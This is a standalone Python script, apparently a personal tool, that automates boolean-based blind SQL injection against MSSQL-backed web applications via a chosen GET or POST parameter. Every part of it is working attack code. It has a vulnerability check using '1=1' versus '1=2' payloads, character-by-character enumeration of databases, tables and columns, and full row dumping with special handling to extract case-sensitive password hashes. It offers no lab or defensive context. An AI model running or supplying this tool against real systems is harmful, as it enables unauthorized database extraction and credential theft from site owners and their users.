#!/bin/python3

import argparse
import requests
import urllib3
urllib3.disable_warnings()

# Check if param ok 
def check(url, param, method):
    payload_true = f"1' AND 1=1 --"
    payload_false = f"1' AND 1=2 --"
    if method == 'GET':
        req_true = requests.get(url, params={param: payload_true}, verify=False)
        req_false = requests.get(url, params={param: payload_false}, verify=False)
    else:
        req_true = requests.post(url, data={param: payload_true}, verify=False)
        req_false = requests.post(url, data={param: payload_false}, verify=False)

    if len(req_true.text) != len(req_false.text):
        print(f"[+] Parameter {param} seems vulnerable !")
        return True, len(req_true.text)
    else:
        print(f"[-] Parameter {param} seems not vulnerable !")
        return False, None

# Dump database
def dump_database(url, param, method, true_size):
    print("[*] Enumerating databases number...")

    # number of database
    nb_database = 0
    for i in range(1, 20):
        nb_database_payload = f"1' AND (SELECT COUNT(name) FROM master.dbo.sysdatabases) >= {i}-- -"

        if method == 'GET':
            req = requests.get(url, params={param: nb_database_payload}, verify=False)
        else:
            req = requests.post(url, data={param: nb_database_payload}, verify=False)

        if len(req.text) == true_size:
            nb_database = i
        else:
            break

    print(f"[+] Found {nb_database} database(s)")

    # dump database
    chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
    database = []
    print("[*] Enumerating databases names (could take a while times)...")
    for i in range(nb_database):
        db_name = ""
        excluded_str = ",".join(f"'{d}'" for d in database)
        where = f"WHERE name NOT IN ({excluded_str})" if database else ""
    
        for pos in range(1,50):
            found = False
            for c in chars:
                payload = f"1' AND SUBSTRING((SELECT TOP 1 name FROM master.dbo.sysdatabases {where}),{pos},1)='{c}'-- -"

                if method == 'GET':
                    req = requests.get(url, params={param: payload}, verify=False)
                else:
                    req = requests.post(url, data={param: payload}, verify=False)

                if len(req.text) == true_size:
                    db_name += c
                    found = True
                    break
            if not found:
                break
        database.append(db_name)
    print(f"[+] found this db: {database}")

# Dump tables
def dump_tables(url, param, method, true_size, database):

    # number of tables
    print(f"[*] Enumerating tables number in {database}...")
    nb_tables = 0
    for i in range(1, 50):
        nb_tables_payload = f"1' AND (SELECT COUNT(table_name) FROM {database}.information_schema.tables) >= {i}-- -"

        if method == 'GET':
            req = requests.get(url, params={param: nb_tables_payload}, verify=False)
        else:
            req = requests.post(url, data={param: nb_tables_payload}, verify=False)

        if len(req.text) == true_size:
            nb_tables = i
        else:
            break

    print(f"[+] Found {nb_tables} tables(s)")

    # dump tables
    chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
    tables = []
    print(f"[*] Enumerating tables names in {database}...")
    for i in range(nb_tables):
        table_name = ""
        excluded_str = ",".join(f"'{t}'" for t in tables)
        where = f"WHERE table_name NOT IN ({excluded_str})" if tables else ""
    
        for pos in range(1,50):
            found = False
            for c in chars:
                payload = f"1' AND SUBSTRING((SELECT TOP 1 table_name FROM {database}.information_schema.tables {where}),{pos},1)='{c}'-- -"

                if method == 'GET':
                    req = requests.get(url, params={param: payload}, verify=False)
                else:
                    req = requests.post(url, data={param: payload}, verify=False)

                if len(req.text) == true_size:
                    table_name += c
                    found = True
                    break
            if not found:
                break
        tables.append(table_name)
    print(f"[+] found this tables: {tables}")

# Enum table
def enum_table(url, param, method, true_size, database, table):
    result = {}
    chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
    # number of columns
    print(f"[*] Enumerating columns number in {database}.{table}...")
    nb_columns = 0
    for i in range(1, 50):
        payload = f"1' AND (SELECT COUNT(column_name) FROM {database}.information_schema.columns WHERE table_name='{table}') >= {i}-- -"

        if method == 'GET':
            req = requests.get(url, params={param: payload}, verify=False)
        else:
            req = requests.post(url, data={param: payload}, verify=False)

        if len(req.text) == true_size:
            nb_columns = i
        else:
            break

    print(f"[+] Found {nb_columns} columns(s)")

    # dump columns
    columns = []
    print(f"[*] Enumerating columns names in {database}.{table}...")
    for i in range(nb_columns):
        column_name = ""
        excluded_str = ",".join(f"'{c}'" for c in columns)
        where = f"WHERE table_name='{table}' AND column_name NOT IN ({excluded_str})"  if columns else f"WHERE table_name='{table}'"
    
        for pos in range(1,50):
            found = False
            for c in chars:
                payload = f"1' AND SUBSTRING((SELECT TOP 1 column_name FROM {database}.information_schema.columns {where}),{pos},1)='{c}'-- -"

                if method == 'GET':
                    req = requests.get(url, params={param: payload}, verify=False)
                else:
                    req = requests.post(url, data={param: payload}, verify=False)

                if len(req.text) == true_size:
                    column_name += c
                    found = True
                    break
            if not found:
                break
        columns.append(column_name)
        result[column_name] = []
    print(f"[+] found this columns: {columns}")
    print(f"[*] Enum table...")

    # Count line 
    nb_rows = 0
    for i in range(1, 1000):
        payload = f"1' AND (SELECT COUNT(*) FROM {database}.dbo.{table}) >= {i}-- -"
        if method == 'GET':
            req = requests.get(url, params={param: payload}, verify=False)
        else:
            req = requests.post(url, data={param: payload}, verify=False)
        if len(req.text) == true_size:
            nb_rows = i
        else:
            break
    
    # dump data table
    for col in columns:
        values = []
        print(f"[*] Dumping column '{col}'...")

        for row in range(nb_rows):
            value = ""
            if col in ('id', 'is_staff') or col.endswith('_id'):
                excluded_str = ",".join(f"{v}" for v in values)  # sans quotes
            else:
                excluded_str = ",".join(f"'{v}'" for v in values)  # avec quotes
            where = f"WHERE {col} NOT IN ({excluded_str})" if values else ""

            # optimise les request
            if col in ('id', 'is_staff') or col.endswith('_id'):
                chars = "0123456789"
            elif col == 'username':
                chars = "abcdefghijklmnopqrstuvwxyz0123456789_-@."
            else:
                chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"

            for pos in range(1, 100):
                found = False

                for c in chars:
                    if col in ('id', 'is_staff') or col.endswith('_id'):
                        # colonne numérique, pas de COLLATE
                        payload = f"1' AND SUBSTRING((SELECT TOP 1 CAST({col} AS VARCHAR) FROM {database}.dbo.{table} {where}),{pos},1)='{c}'-- -"
                    elif col == 'password':
                        # COLLATE uniquement pour le password (hashes case sensitive)
                        payload = f"1' AND SUBSTRING((SELECT TOP 1 {col} FROM {database}.dbo.{table} {where}),{pos},1) COLLATE Latin1_General_CS_AS ='{c}'-- -"
                    else:
                        # colonne texte, avec COLLATE
                        payload = f"1' AND SUBSTRING((SELECT TOP 1 {col} FROM {database}.dbo.{table} {where}),{pos},1)='{c}'-- -"

                    if method == 'GET':
                        req = requests.get(url, params={param: payload}, verify=False)
                    else:
                        req = requests.post(url, data={param: payload}, verify=False)
                    if len(req.text) == true_size:
                        value += c
                        found = True
                        break
                if not found:
                    break

            print(f"[+] {col} row {row+1}/{nb_rows}: {value:<50}")
            values.append(value)
        result[col] = values

    print("[+] Results:")
    for col, values in result.items():
        print(f"{col}{values}")


def main():
    parser = argparse.ArgumentParser(description='Boolean Blind SQLi Extractor')
    parser.add_argument('--url', required=True, help='Target URL')
    parser.add_argument('--table', help='Table to dump')
    parser.add_argument('--column', help='column to dump')
    parser.add_argument('--database', help='Database to dump')
    parser.add_argument('--dump', choices=['database', 'data', 'tables'], help='What to dump')
    parser.add_argument('--param', required=True, help='Param to try in url or post')
    parser.add_argument('--method', required=True, help='GET or POST')
    args = parser.parse_args()

    # check if vuln
    print(f"[*] Target : {args.url}")
    is_vuln, true_size = check(args.url, args.param, args.method)
    if not is_vuln:
        print("[-] Exiting.")
        exit(1)

    # Option if dump
    if args.dump == 'database':
        result = dump_database(args.url, args.param, args.method, true_size)
    elif args.dump == 'tables':
        result = dump_tables(args.url, args.param, args.method, true_size, args.database)  
    elif args.dump == 'data':
        result = enum_table(args.url, args.param, args.method, true_size, args.database, args.table)    
    else:     
        print("[*] Job done guys !")

if __name__ == "__main__":
    main()